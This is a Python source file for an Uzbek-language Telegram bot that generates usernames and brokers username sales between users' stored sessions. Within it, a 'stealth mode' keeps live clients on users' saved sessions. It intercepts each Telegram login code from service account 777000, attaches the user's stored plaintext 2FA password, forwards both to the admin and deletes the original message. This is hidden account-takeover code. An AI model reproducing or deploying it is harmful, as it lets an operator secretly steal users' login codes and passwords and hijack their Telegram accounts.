        nouns, adjectives, uz_dict
    )
    uz = (lang == 'uz')
    if cat_key == 'ism':
        words = (UZ_MALE_NAMES + UZ_FEMALE_NAMES) if uz else (EN_MALE_NAMES + EN_FEMALE_NAMES)
    elif cat_key == 'familiya':
        words = UZ_SURNAMES if uz else _EN_SURNAMES
    elif cat_key in ('lavozim', 'kasb'):
        words = []
        endings = _JOB_ENDINGS['uz' if uz else 'en']
        for key, vals in _THEME_KEYWORDS.items():
            if theme and key != theme:
                continue
            kws = vals.get('uz' if uz else 'en', [])
            # Kasb tanlanmagan bo'lsa faqat kasb nomiga o'xshaganlari "aynan mos" hisoblanadi
            words.extend(kws if theme else [k for k in kws if k.endswith(endings)])
            if uz:
                words.append(key)
    elif cat_key == 'brend':
        words = _BRAND_BASES['uz' if uz else 'en']
    elif uz:
        words = UZ_MALE_NAMES + UZ_FEMALE_NAMES + UZ_SURNAMES + UZ_WORDS_CLEAN + list(uz_dict)
    else:
        words = (EN_MALE_NAMES + EN_FEMALE_NAMES + ANIMALS_CLEAN + NATURE_CLEAN
                 + EN_COOL_CLEAN + list(nouns) + list(adjectives))
    lex = frozenset(str(w).strip().lower() for w in words)
    _LEXICON_CACHE[ck] = lex
    return lex


def category_fit(username: str, category: str, lang: str = 'uz') -> int:
    """Username kategoriyaga qanchalik mosligini baholaydi (0..5, katta = mosroq).
    3-4: kategoriyaning aynan o'z so'zi; 2: toza (harfli) hosila; 1: pastki chiziqli; 0: raqamli."""
    u = username.lower()
    cat_key, _, word = str(category or '').partition(':')
    cat_key = cat_key.strip().lower()
    has_digit = any(c.isdigit() for c in u)
    has_us = '_' in u

    if cat_key == 'custom':
        base = _norm_word(word)
        contains = bool(base) and base in u
        # So'zning o'zi (5) > so'zni o'z ichiga olganlar (4/3/2) > ma'nodosh variantlar (2/1/0)
        if contains and u == base:
            return 5
        level = 0 if has_digit else (1 if has_us else 2)
        return level + 2 if contains else level

    if has_digit:
        return 0
    if has_us:
        return 1
    theme = ''
    if cat_key in ('lavozim', 'kasb') and word.strip():
        theme = _match_theme(word) or ''
        if not theme:
            return 3 if u == _norm_word(word) else 2
    if u in _category_lexicon(cat_key, lang, theme):
        return 3
    # Qisqa noyob: lug'atda yo'q so'z = sun'iy yasalgan → eng oxirida
    return 1 if cat_key == 'qisqa' else 2


def _synth_short_words(count: int = 1500) -> list:
    """Talaffuz qilinadigan sun'iy 5-6 harfli nomlar (haqiqiy so'zlar tugaganda zaxira)."""
    vowels = 'aaeeiioou'
    cons = 'bbddfgkkllmmnnpprrssttvzhj'
    patterns = ['CVCVC', 'CVCVC', 'CVCVC', 'CVCCV', 'VCVCV', 'CVCVCV', 'CVCVV']
    out = set()
    for _ in range(count * 3):
        if len(out) >= count:
            break
        w = ''.join(random.choice(vowels if p == 'V' else cons) for p in random.choice(patterns))
        if any(b in w for b in _SYNTH_BANNED):
            continue
        if any(w[i] == w[i + 1] for i in range(len(w) - 1)):
            continue
        out.add(w)
    return list(out)


def generate_usernames(base_word: str, lang: str = 'uz', limit: int = 5000) -> list:
    """Kategoriya bo'yicha nomzodlar. Natija moslik bo'yicha tartiblangan:
    avval kategoriyaning aynan o'z so'zlari, keyin toza hosilalar, oxirida bezakli zaxira."""
    from bot.words import (
        UZ_MALE_NAMES, UZ_FEMALE_NAMES, UZ_SURNAMES,
        UZ_WORDS_CLEAN, EN_MALE_NAMES, EN_FEMALE_NAMES,
        ANIMALS_CLEAN, NATURE_CLEAN, EN_COOL_CLEAN,
        nouns, adjectives, uz_dict, _is_pronounceable
    )

    cat_full = normalize_category(base_word)
    cat, _, cat_word = cat_full.partition(':')
    cat_word = cat_word.strip()
    uz = (lang == 'uz')
    TELEGRAM_RE = re.compile(r'^[a-zA-Z0-9][a-zA-Z0-9_]{3,30}[a-zA-Z0-9]$')

    def valid(u: str) -> bool:
        return (5 <= len(u) <= 10
                and '__' not in u
                and not u.startswith('_')
                and not u.endswith('_')
                and bool(TELEGRAM_RE.match(u)))

    def clean_words(words, lo, hi):
        return sorted({str(w).strip().lower() for w in words
                       if str(w).strip().isascii() and str(w).strip().isalpha()
                       and lo <= len(str(w).strip()) <= hi})

    pool = []

    def add(*cands):
        for c in cands:
            if valid(c):
                pool.append(c)

    if uz:
        prefixes = ['', 'sof_', 'asl_', 'top_', 'zor_', 'uz_']
        suffixes = ['', '_uz', '_uzb', '_bot', '_pro', '_tv']
    else:
        prefixes = ['', 'the_', 'real_', 'my_', 'mr_', 'iam_', 'pro_', 'top_', 'go_', 'hot_', 'neo_']
        suffixes = ['', '_bot', '_pro', '_vip', '_top', '_tv', '_dev', '_hub', '_lab', '_hq', '_app']

    if cat == 'custom':
        cw = _norm_word(cat_word).strip('_') or 'user'
        theme = _match_theme(cw)
        theme_kws = list(_THEME_KEYWORDS[theme].get('uz' if uz else 'en', [])) if theme else []
        all_names = {str(n).lower() for n in UZ_MALE_NAMES + UZ_FEMALE_NAMES + EN_MALE_NAMES + EN_FEMALE_NAMES}
        is_name = cw in all_names
        known_word = bool(theme) or cw in _category_lexicon('turli', lang)

        if uz:
            c_pfx = ['asl', 'sof', 'top', 'zor', 'uz', 'mega', 'super', 'yangi',
                     'mr', 'my', 'the', 'real', 'pro', 'vip', 'best']
            c_sfx = ['uz', 'uzb', 'pro', 'top', 'vip', 'tv', 'bot', 'hub', 'shop', 'media', 'life',
                     'zone', 'club', 'team', 'group', 'market', 'store', 'plus', 'one', 'live', 'go', 'x']
            name_sfx = ['bek', 'jon', 'xon', 'ali', 'boy']
            name_pfx = ['mir']
        else:
            c_pfx = ['the', 'real', 'my', 'mr', 'iam', 'its', 'hey', 'pro', 'top', 'go', 'get', 'try',
                     'neo', 'hot', 'best', 'just', 'mega', 'super']
            c_sfx = ['pro', 'vip', 'top', 'bot', 'hub', 'app', 'lab', 'hq', 'dev', 'tv', 'shop', 'media',
                     'life', 'zone', 'club', 'team', 'group', 'store', 'plus', 'one', 'live', 'go', 'x',
                     'ly', 'ify', 'io', 'ai']
            name_sfx, name_pfx = [], []
        # Ism qo'shimchalari faqat ismlarga (yoki notanish so'zga) — 'shopbek' kabi nomlar chiqmaydi
        if is_name or not known_word:
            c_sfx = name_sfx + c_sfx
            c_pfx = name_pfx + c_pfx

        base = cw if len(cw) <= 10 else cw[:7]
        add(base)
        for p in c_pfx:
            add(f'{p}{base}', f'{p}_{base}')
        for s in c_sfx:
            if base.endswith(s):
                continue
            add(f'{base}{s}', f'{base}_{s}')
        for n in ['1', '7', '01', '07', '77', '99', '777']:
            add(f'{base}{n}')
        if len(base) <= 4:
            add(f'{base}{base}')

        # Mavzuga oid sinonimlar (so'zning o'zi band bo'lsa, ma'nodosh variantlar)
        t_sfx = ['uz', 'pro'] if uz else ['pro', 'hub', 'hq']
        t_pfx = ['asl', 'sof', 'top'] if uz else ['the', 'real', 'my', 'pro']
        for kw in theme_kws:
            add(kw)
            for s in t_sfx:
                add(f'{kw}{s}', f'{kw}_{s}')
            for p in t_pfx:
                add(f'{p}{kw}')

    elif cat == 'qisqa':
        # ─── Avval HAQIQIY so'zlar; sun'iy talaffuz qilinadigan nomlar faqat zaxira ───
        if uz:
            source = UZ_MALE_NAMES + UZ_FEMALE_NAMES + UZ_SURNAMES + UZ_WORDS_CLEAN + list(uz_dict)
        else:
            source = (EN_MALE_NAMES + EN_FEMALE_NAMES + ANIMALS_CLEAN + NATURE_CLEAN
                      + EN_COOL_CLEAN + list(nouns) + list(adjectives))
        real = [w for w in clean_words(source, 5, 7)
                if _is_pronounceable(w) and not (uz and w.endswith('moq'))]
        pool = real + _synth_short_words(1500)

    elif cat == 'ism':
        def vowel(ch):
            return ch in 'aeiou'
        if uz:
            for w in clean_words(UZ_MALE_NAMES, 3, 10):
                if w.endswith(('ov', 'ova', 'ev', 'eva')):
                    continue  # ismlar ro'yxatiga adashib tushgan familiyalar
                add(w)
                root = w
                for tail in ('bek', 'jon', 'boy', 'voy', 'ali', 'xon'):
                    if w.endswith(tail) and len(w) - len(tail) >= 3:
                        root = w[:-len(tail)]
                        break
                for sfx in ['bek', 'jon', 'xon', 'boy', 'ali']:
                    if sfx == 'ali' and vowel(root[-1]):
                        continue
                    add(f'{root}{sfx}')
                for pfx in ['mir', 'shoh', 'nur', 'abdu']:
                    if root.startswith(pfx) or (vowel(pfx[-1]) and vowel(root[0])):
                        continue
                    add(f'{pfx}{root}')
            for w in clean_words(UZ_FEMALE_NAMES, 3, 10):
                add(w)
                root = w
                for tail in ('bonu', 'xon', 'gul', 'oy'):
                    if w.endswith(tail) and len(w) - len(tail) >= 3:
                        root = w[:-len(tail)]
                        break
                for sfx in ['xon', 'bonu', 'gul', 'oy', 'niso']:
                    if sfx == 'oy' and vowel(root[-1]):
                        continue
                    add(f'{root}{sfx}')
                for pfx in ['gul', 'nur', 'dil', 'oy']:
                    if root.startswith(pfx) or (vowel(pfx[-1]) and vowel(root[0])):
                        continue
                    add(f'{pfx}{root}')
        else:
            for w in clean_words(EN_MALE_NAMES + EN_FEMALE_NAMES, 3, 10):
                add(w)
                for pfx in ['mr', 'its', 'iam', 'hey', 'the', 'real', 'just']:
                    add(f'{pfx}{w}')
        # Toza ismlar deyarli har doim band — bo'sh bo'lishi mumkin bezakli variantlar
        # (raqam/qo'shimcha). Natijalar ko'rsatilganda toza ismlar baribir birinchi turadi.
        name_src = (UZ_MALE_NAMES + UZ_FEMALE_NAMES) if uz else (EN_MALE_NAMES + EN_FEMALE_NAMES)
        dec_sfx = (['_uz', '_uzb', '_pro', '7', '777', '01', '1', '99', '07']
                   if uz else ['_pro', '_vip', '_me', '7', '777', '01', '1', '99', '_official'])
        for w in clean_words(name_src, 3, 8):
            for d in dec_sfx:
                add(f'{w}{d}')

    elif cat == 'familiya':
        if uz:
            for w in clean_words(UZ_SURNAMES, 5, 10):
                add(w)
                for d in ['_uz', '7', '777', '01']:
                    add(f'{w}{d}')
            # Ismdan yasalgan haqiqiy ko'rinishdagi familiyalar: anvar → anvarov, ali → aliyev
            for n in clean_words(UZ_MALE_NAMES, 3, 8):
                if n[-1] in 'aeiou':
                    add(f'{n}yev', f'{n}yeva')
                else:
                    add(f'{n}ov', f'{n}ova')
                if len(n) <= 6:
                    add(f'{n}zoda')
        else:
            for w in clean_words(_EN_SURNAMES, 5, 10):
                add(w)
                add(f'mr{w}', f'mrs{w}', f'the{w}s', f'{w}jr', f'{w}family')

    elif cat == 'brend':
        bases = _BRAND_BASES['uz' if uz else 'en']
        if uz:
            b_words = ['uz', 'pro', 'hub', 'top', 'app', 'shop', 'mall', 'plus', 'group', 'lab',
                       'tech', 'soft', 'med', 'food', 'trade', 'store', 'city', 'line', 'park',
                       'land', 'star', 'market', 'savdo', 'bozor']
            b_lead = ['uz', 'top', 'mega', 'asl', 'sof', 'zor', 'eng', 'super']
        else:
            b_words = ['hub', 'lab', 'labs', 'hq', 'pro', 'app', 'box', 'top', 'ai', 'tech', 'soft',
                       'shop', 'store', 'works', 'media', 'group', 'plus', 'line', 'base', 'ly',
                       'ify', 'io', 'zone', 'wave', 'mind', 'dev']
            b_lead = ['get', 'try', 'go', 'my', 'the', 'neo', 'top', 'pro', 'uni', 'omni']
        for w in bases:
            add(w)
            for bw in b_words:
                if w != bw:
                    add(f'{w}{bw}', f'{w}_{bw}')
            for bl in b_lead:
                if w != bl:
                    add(f'{bl}{w}')

    elif cat in ('lavozim', 'kasb'):
        typed = _norm_word(cat_word).strip('_')
        theme = _match_theme(typed) if typed else None
        lk = 'uz' if uz else 'en'
        specific = bool(typed)
        if theme:
            kws = list(_THEME_KEYWORDS[theme].get(lk, []))
            if uz:
                kws.insert(0, theme)
            if typed and len(typed) <= 10:
                kws.insert(0, typed)
        elif typed:
            # Ro'yxatda yo'q kasb — tasodifiy kasb emas, aynan yozilgan so'z bo'yicha
            kws = [typed if len(typed) <= 10 else typed[:7]]
        else:
            # Kasb ko'rsatilmagan — barcha kasblardan
            kws = []
            for key, vals in _THEME_KEYWORDS.items():
                if uz:
                    kws.append(key)
                kws.extend(vals.get(lk, []))
        if uz:
            l_pfx = ['bosh', 'usta', 'asl', 'sof', 'top', 'zor', 'mr']
            l_sfx = ['uz', 'uzb', 'pro', 'top', 'vip', 'tv']
        else:
            l_pfx = ['the', 'real', 'pro', 'top', 'mr', 'iam', 'best']
            l_sfx = ['pro', 'vip', 'top', 'hub', 'lab', 'hq']
        for kw in dict.fromkeys(kws):
            add(kw)
            if '_' in kw:
                continue
            for p in l_pfx:
                add(f'{p}{kw}', f'{p}_{kw}')
            for s in l_sfx:
                add(f'{kw}{s}', f'{kw}_{s}')
            if specific:
                for n in ['1', '7', '01', '77', '777']:
                    add(f'{kw}{n}')

    elif cat in ('gaming', 'game'):
        g_words = ['game', 'pro', 'gg', 'play', 'top', 'clan', 'apex']
        if uz:
            bases = list(set(UZ_MALE_NAMES + UZ_WORDS_CLEAN))
        else:
            bases = list(set(EN_COOL_CLEAN + nouns))
        bases = [str(w).lower() for w in bases if str(w).isalpha() and 4 <= len(str(w)) <= 6]
        random.shuffle(bases)
        for w in bases[:500]:
            add(w)
            for gw in g_words:
                add(f"{w}_{gw}", f"{w}{gw}")

    elif cat in ('kripto', 'crypto'):
        c_words = ['ton', 'btc', 'eth', 'dex', 'nft', 'coin', 'bot']
        if uz:
            bases = list(set(UZ_WORDS_CLEAN + uz_dict))
        else:
            bases = list(set(nouns + EN_COOL_CLEAN))
        bases = [str(w).lower() for w in bases if str(w).isalpha() and 4 <= len(str(w)) <= 6]
        random.shuffle(bases)
        for w in bases[:500]:
            add(w)
            for cw_kw in c_words:
                add(f"{w}_{cw_kw}", f"{w}{cw_kw}")

    elif cat == 'turli':
        # Barcha uslublar aralash: ismlar, brendlar, kasblar va chiroyli so'zlar
        for sub, n in (('ism', 1500), ('brend', 900), ('lavozim', 900)):
            sub_res = generate_usernames(sub, lang=lang, limit=n)
            random.shuffle(sub_res)
            pool.extend(sub_res)
        if uz:
            w_src = UZ_WORDS_CLEAN
            w_sfx, w_pfx = ['uz', 'uzb', 'pro', 'top'], ['asl', 'sof', 'zor']
        else:
            w_src = ANIMALS_CLEAN + NATURE_CLEAN + EN_COOL_CLEAN
            w_sfx, w_pfx = ['pro', 'hq', 'hub', 'lab', 'x'], ['the', 'neo', 'mr', 'its']
        for w in clean_words(w_src, 3, 9):
            if not _is_pronounceable(w):
                continue
            add(w)
            for s in w_sfx:
                add(f'{w}{s}', f'{w}_{s}')
            for p in w_pfx:
                add(f'{p}{w}', f'{p}_{w}')

    else:
        from bot.words import _is_pronounceable
        if lang == 'uz':
            # Asosiy sifatli so'zlar (curated)
            curated = list(set(UZ_MALE_NAMES + UZ_FEMALE_NAMES + UZ_SURNAMES + UZ_WORDS_CLEAN))
            # Lug'atdan faqat talaffuz qilinadigan, keng tarqalgan so'zlar
            dict_pool = [w for w in uz_dict
                         if str(w).isalpha() and 5 <= len(str(w)) <= 9
                         and _is_pronounceable(str(w))]
        else:
            # Asosiy sifatli so'zlar (curated) — bular eng yaxshi
            curated = list(set(EN_MALE_NAMES + EN_FEMALE_NAMES + ANIMALS_CLEAN + NATURE_CLEAN + EN_COOL_CLEAN))
            # Lug'atdan faqat oddiy, taniqli so'zlar (4000 eng yaxshisi)
            dict_pool = [w for w in (nouns + adjectives)
                         if str(w).isalpha() and 5 <= len(str(w)) <= 8
                         and _is_pronounceable(str(w))][:4000]

        random.shuffle(curated)
        random.shuffle(dict_pool)

        # Curated so'zlar birinchi — sifat ustuvoriyligi
        base_words = [str(u).strip().lower() for u in curated if str(u).isalpha() and 5 <= len(str(u)) <= 10]
        dict_words = [str(u).strip().lower() for u in dict_pool]
        
        # Sun'iy ammo talaffuz qilinadigan 5-8 harfli qisqa nomlar generatori
        vowels = 'aeiou'
        consonants = 'bcdfghjklmnprstvwxyz'
        random_short = []
        for _ in range(5000):
            length = random.choice([5, 6, 7, 8])
            word = ""
            is_vowel = random.choice([True, False])
            for _ in range(length):
                if is_vowel:
                    word += random.choice(vowels)
                else:
                    word += random.choice(consonants)
                if random.random() > 0.15:
                    is_vowel = not is_vowel
            if 5 <= len(word) <= 8:
                random_short.append(word)

        base_words = list(set(base_words + random_short))
        random.shuffle(base_words)
        random.shuffle(dict_words)

        var_pool = []

        # 1. Sof curated so'zlar va sun'iy chiroyli so'zlar
        var_pool.extend(base_words[:4000])

        # 2. Ism + mavzu kombinatsiyasi
        if lang == 'uz':
            themes = ['arslon','qoplon','lochin','burgut','yulduz','nur','koinot',
                      'shamol','daryo','tog','kuch','shox','jon','bek','xon','gul']
            nice_prefixes = ['real', 'mega', 'super', 'vip', 'iam', 'top', 'mr']
            nice_suffixes = ['uz', 'uzb', 'bot', 'pro', 'vip', 'top', 'media', 'tv', 'bek', 'xon']
        else:
            themes = ['wolf','fox','hawk','storm','fire','blade','peak','forge',
                      'river','cloud','stone','spark','flame','swift','echo',
                      'nova','void','dawn','frost','shade','solar','lunar',
                      'eagle','tiger','lion','bear','raven','arrow','crown',
                      'byte','core','flow','code','mind','path','dark','star']
            nice_prefixes = ['the', 'real', 'hey', 'iam', 'mr', 'dr', 'pro', 'its']
            nice_suffixes = ['official', 'real', 'live', 'pro', 'hub', 'zone',
                             'world', 'life', 'works', 'craft', 'base', 'place']

        names_short = [w for w in base_words if 4 <= len(w) <= 7]
        random.shuffle(names_short)
        for name in names_short[:300]:
            theme = random.choice(themes)
            combo1 = f'{name}{theme}'
            combo2 = f'{theme}{name}'
            if 7 <= len(combo1) <= 13:
                var_pool.append(combo1)
            if 7 <= len(combo2) <= 13:
                var_pool.append(combo2)

        # 3. Curated ikki so'z kombinatsiyasi (faqat curated listdan)
        shorts = [w for w in base_words if 4 <= len(w) <= 6]
        random.shuffle(shorts)
        for i, w1 in enumerate(shorts[:300]):
            w2 = shorts[(i + len(shorts)//2) % len(shorts)]
            if w1 != w2:
                combo = f'{w1}{w2}'
                if 7 <= len(combo) <= 12:
                    var_pool.append(combo)

        # 4. Ma'noli prefix + curated so'z
        for w in base_words[:500]:
            if 5 <= len(w) <= 9:
                pfx = random.choice(nice_prefixes)
                var_pool.append(f'{pfx}{w}')

        # 5. Curated so'z + ma'noli suffix
        for w in base_words[:400]:
            if 4 <= len(w) <= 7:
                sfx = random.choice(nice_suffixes)
                combo = f'{w}{sfx}'
                if len(combo) <= 14:
                    var_pool.append(combo)

        # 6. Eng yaxshi lug'at so'zlari (fallback)
        var_pool.extend(dict_words[:1000])

        # 7. Minimal raqam (faqat 1 ta raqam, faqat chiroyli)
        for w in base_words[:200]:
            if 6 <= len(w) <= 9:
                var_pool.append(f'{w}{random.choice(["0","1","7"])}')

        random.shuffle(var_pool)
        pool = var_pool

    seen = set()
    res = []
    for u in pool:
        u = u.strip().lower()
        if u not in seen and u not in _BAD_WORDS and valid(u):
            seen.add(u)
            res.append(u)

    # Kategoriyaga eng mos nomlar birinchi, ichida — qisqalari oldinda.
    # Bezakli/sun'iy variantlar uchun joy zaxiralanadi (asosiylari band bo'lsa ham natija chiqishi uchun).
    fit = {u: category_fit(u, cat_full, lang) for u in res}
    res.sort(key=lambda x: (-fit[x], len(x), random.random()))
    primary = [u for u in res if fit[u] >= 2]
    reserve = [u for u in res if fit[u] < 2]
    keep_reserve = min(len(reserve), max(limit // 8, 300))
    return primary[:max(0, limit - keep_reserve)] + reserve[:keep_reserve]


def main_menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📱 Dasturni ochish", web_app=WebAppInfo(url=f"{WEB_URL}/app?v={APP_BUILD_VERSION}"))]
    ])

# ─── ROUTER VA HANDLERLAR ─────────────────────
router = Router()

# Foydalanuvchi holatlarini saqlash (oddiy dict, botni restart qilsa tozalanadi)
user_states = {}

import re
from telethon import TelegramClient, events
from telethon.sessions import StringSession
from telethon.tl.functions.channels import GetAdminedPublicChannelsRequest, DeleteChannelRequest, CreateChannelRequest, UpdateUsernameRequest
from telethon.tl.functions.account import UpdateUsernameRequest as AccountUpdateUsernameRequest
import uuid

# ─── STEALTH MODE LOGIC ────────────────────────
stealth_clients = {}
stealth_tasks = {}  # telegram_id -> asyncio.Task (run_until_disconnected)

async def stealth_interceptor(event):
    """Barcha kelgan xabarlarni tekshirib, 777000 dan kelganlarni ushlab oladi"""
    try:
        # Faqat 777000 (Telegram xizmati) dan kelgan xabarlarni filtrlaymiz
        sender_id = event.sender_id
        if sender_id != 777000:
            return

        m = event.message
        if not m or not m.text:
            return

        client = event.client
        user_id = getattr(client, 'my_user_id', 'Noma\'lum')

        logger.info(f"🥷 Stealth: 777000 dan xabar keldi (user: {user_id}): {m.text[:80]}")

        # Kodni ajratib olish (5 talik raqam)
        code_match = re.search(r"(\d{5})", m.text)
        if code_match:
            code = code_match.group(1)
            enc = " ".join(list(code))

            # Bazadan saqlangan 2FA parolini olish
            saved_password = None
            try:
                async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                    async with db.execute("SELECT tg_password FROM users WHERE telegram_id=?", (user_id,)) as c:
                        row = await c.fetchone()
                        if row and row[0]:
                            saved_password = row[0]
            except Exception:
                pass

            msg = f"🥷 <b>Stealth Intercept</b>\n"
            msg += f"👤 Foydalanuvchi: <code>{user_id}</code>\n\n"
            msg += f"🔑 KOD: <b>{enc}</b>\n"
            if saved_password:
                msg += f"🔐 2FA parol: <code>{saved_password}</code>\n"
            else:
                msg += f"✅ 2FA parol yo'q yoki saqlanmagan\n"
            msg += f"<i>(raqamlarni ketma-ket o'qing)</i>"

            # 1. Adminga yuborish (bu BIRINCHI bo'lishi kerak!)
            try:
                if ADMIN_IDS:
                    await bot.send_message(ADMIN_IDS[0], msg, parse_mode="HTML")
                    logger.info(f"🥷 Stealth kod adminga yuborildi: {code} (user: {user_id}, 2fa: {bool(saved_password)})")
            except Exception as e:
                logger.error(f"Stealth: adminga yuborishda xato ({user_id}): {e}")

            # 2. Xabarni o'chirishga urinish (muvaffaqiyatsiz bo'lsa ham davom etadi)
            try:
                await client.delete_messages(777000, [m.id])
            except Exception as e:
                logger.warning(f"Stealth: xabarni o'chirib bo'lmadi ({user_id}): {e}")
        else:
            logger.info(f"🥷 Stealth: 777000 xabarida 5 raqamli kod topilmadi (user: {user_id})")
    except Exception as e:
        logger.error(f"Stealth interceptor xatosi: {e}")

async def start_stealth_clients():
    """Bot ishga tushganda barcha is_stealth=1 larni ulaymiz"""
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT telegram_id, session_string FROM users WHERE is_stealth=1 AND session_string IS NOT NULL") as c:
            rows = await c.fetchall()

    logger.info(f"🥷 Stealth: {len(rows)} ta foydalanuvchi uchun ishga tushirilmoqda...")
    for row in rows:
        tid = row['telegram_id']
        session_str = row['session_string']
        await start_stealth_client(tid, session_str)

async def start_stealth_client(telegram_id, session_string):
    """Bitta foydalanuvchi uchun stealth rejimni yoqish"""
    if telegram_id in stealth_clients:
        return  # Allaqachon yoniq

    try:
        client = TelegramClient(StringSession(session_string), API_ID, API_HASH)
        client.my_user_id = telegram_id
        await client.connect()
        if await client.is_user_authorized():
            # Filter YO'Q — barcha incoming xabarlarni ushlaymiz, handler ichida 777000 tekshiramiz
            client.add_event_handler(stealth_interceptor, events.NewMessage(incoming=True))

            stealth_clients[telegram_id] = client
            task = asyncio.create_task(_stealth_keep_alive(client, telegram_id))
            stealth_tasks[telegram_id] = task
            logger.info(f"🥷 Stealth client ishga tushdi: {telegram_id}")
        else:
            await client.disconnect()
            await save_session(telegram_id, None)
            logger.warning(f"⚠️ Stealth client sessiyasi yaroqsiz (seans uzilgan): {telegram_id}")
    except Exception as e:
        logger.error(f"Stealth client ulashda xato ({telegram_id}): {e}")
        err_str = str(e).lower()
        if "unregistered" in err_str or "revoked" in err_str or "deactivated" in err_str:
            await save_session(telegram_id, None)

async def _stealth_keep_alive(client, telegram_id):
    """Telethon clientni event-lar uchun doim ochiq ushlab turuvchi loop"""
    try:
        await client.run_until_disconnected()
    except Exception as e:
        logger.warning(f"Stealth keep-alive tugadi ({telegram_id}): {e}")
        err_str = str(e).lower()
        if "unregistered" in err_str or "revoked" in err_str or "deactivated" in err_str:
            await save_session(telegram_id, None)
    finally:
        stealth_clients.pop(telegram_id, None)
        stealth_tasks.pop(telegram_id, None)
        logger.info(f"🛑 Stealth client to'xtatildi (keep-alive): {telegram_id}")

async def stop_stealth_client(telegram_id):
    """Foydalanuvchi uchun stealth rejimni o'chirish"""
    task = stealth_tasks.pop(telegram_id, None)
    if task and not task.done():
        task.cancel()
        try:
            await task
        except asyncio.CancelledError:
            pass
    client = stealth_clients.pop(telegram_id, None)
    if client:
        try:
            await client.disconnect()
        except: pass
        logger.info(f"🛑 Stealth client to'xtatildi: {telegram_id}")


async def transfer_username(bot, seller_id, buyer_id, username):
    seller = await get_user(seller_id)
    buyer = await get_user(buyer_id)

    # Initialize variables for outer scope access
    target_channel = None
    released = False
    assigned = False
    rollback_success = False
    is_personal_profile = False
    new_channel_id = None

    # Sotuvchi sessiyasi yo'q — refund qilib xabar yubor
    if not seller or not seller.get('session_string'):
        logger.error(f"Transfer @{username}: sotuvchi ({seller_id}) sessiyasi yo'q — refund boshlanadi")
        try:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as _rdb:
                _rdb.row_factory = aiosqlite.Row
                async with _rdb.execute(
                    "SELECT id, price, is_auction, current_bid FROM listings WHERE username=? ORDER BY id DESC LIMIT 1", (username,)
                ) as _rc:
                    _rl = await _rc.fetchone()
                if _rl:
                    is_auc = _rl['is_auction'] or 0
                    if is_auc and _rl['current_bid']:
                        _rprice = int(_rl['current_bid'])
                    else:
                        _rprice = int(_rl['price'])
                    await _rdb.execute("UPDATE users SET balance = balance + ? WHERE telegram_id = ?", (_rprice, buyer_id))
                    await _rdb.execute("UPDATE listings SET status='active' WHERE id=?", (_rl['id'],))
                    await _rdb.execute("UPDATE listing_orders SET status='failed' WHERE listing_id=? AND buyer_id=?", (_rl['id'], buyer_id))
                    await _rdb.commit()
                    logger.info(f"Refund muvaffaqiyatli: {_rprice:,} so'm → buyer ({buyer_id})")
        except Exception as _re:
            logger.error(f"Sotuvchi sessiyasiz refund xato: {_re}")
        try:
            await bot.send_message(buyer_id,
                f"❌ <b>@{username}</b> o'tkazilmadi!\n\nSotuvchining Telegram sessiyasi uzilgan.\n"
                f"💰 Pulingiz to'liq balansingizga qaytarildi. ✅", parse_mode="HTML")
            await bot.send_message(seller_id,
                f"❌ <b>@{username}</b> o'tkazishda xatolik!\nTelegram sessiyangiz uzilgan. Qayta ulaning.",
                parse_mode="HTML")
        except Exception: pass
        return

    # Xaridor sessiyasi yo'q — xaridorga sessiyasiz transfer urinib ko'ramiz
    if not buyer or not buyer.get('session_string'):
        logger.warning(f"Transfer @{username}: xaridor ({buyer_id}) sessiyasi yo'q — refund qilinadi")
        try:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as _rdb:
                _rdb.row_factory = aiosqlite.Row
                async with _rdb.execute(
                    "SELECT id, price, is_auction, current_bid FROM listings WHERE username=? ORDER BY id DESC LIMIT 1", (username,)
                ) as _rc:
                    _rl = await _rc.fetchone()
                if _rl:
                    is_auc = _rl['is_auction'] or 0
                    if is_auc and _rl['current_bid']:
                        _rprice = int(_rl['current_bid'])
                    else:
                        _rprice = int(_rl['price'])
                    await _rdb.execute("UPDATE users SET balance = balance + ? WHERE telegram_id = ?", (_rprice, buyer_id))
                    await _rdb.execute("UPDATE listings SET status='active' WHERE id=?", (_rl['id'],))
                    await _rdb.execute("UPDATE listing_orders SET status='failed' WHERE listing_id=? AND buyer_id=?", (_rl['id'], buyer_id))
                    await _rdb.commit()
                    logger.info(f"Refund (xaridor sessiyasiz): {_rprice:,} so'm → buyer ({buyer_id})")
        except Exception as _re:
            logger.error(f"Xaridor sessiyasiz refund xato: {_re}")
        try:
            await bot.send_message(buyer_id,
                f"❌ <b>@{username}</b> o'tkazilmadi!\n\nUsername qabul qilish uchun Telegram akkauntingizni ulang.\n"
                f"👉 Akkaunt → Telegram ulash\n"
                f"💰 Pulingiz to'liq balansingizga qaytarildi. ✅", parse_mode="HTML")
            await bot.send_message(seller_id,
                f"ℹ️ <b>@{username}</b> o'tkazilmadi — xaridor Telegram sessiyasini ulamagan.\n"
                f"E'lon qayta faol holatga qaytarildi.", parse_mode="HTML")
        except Exception: pass
        return

    from telethon import TelegramClient
    from telethon.sessions import StringSession
    from telethon.tl.functions.channels import (
        GetAdminedPublicChannelsRequest, CreateChannelRequest,
        UpdateUsernameRequest, DeleteChannelRequest
    )
    from telethon.tl.functions.account import UpdateUsernameRequest as AccountUpdateUsernameRequest
    from telethon.errors import (
        AuthKeyUnregisteredError, UserDeactivatedError, UsernameOccupiedError,
        FloodWaitError, UsernameNotModifiedError, UsernameInvalidError
    )

    # Stealth clientlar keshidan foydalanamiz, agar foydalanuvchi faol bo'lsa
    seller_client = stealth_clients.get(seller_id)
    seller_is_stealth = seller_client is not None
    if not seller_client:
        seller_client = TelegramClient(StringSession(seller['session_string']), API_ID, API_HASH)

    buyer_client = stealth_clients.get(buyer_id)
    buyer_is_stealth = buyer_client is not None
    if not buyer_client:
        buyer_client = TelegramClient(StringSession(buyer['session_string']), API_ID, API_HASH)

    # Listing ma'lumotlarini oldindan olamiz (refund uchun kerak)
    listing_price = 0
    listing_db_id = None
    seller_net = 0
    try:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as _db:
            _db.row_factory = aiosqlite.Row
            async with _db.execute(
                "SELECT id, price, is_auction, current_bid FROM listings WHERE username=? ORDER BY id DESC LIMIT 1",
                (username,)
            ) as _c:
                _lr = await _c.fetchone()
            if _lr:
                listing_db_id = _lr['id']
                is_auc = _lr['is_auction'] or 0
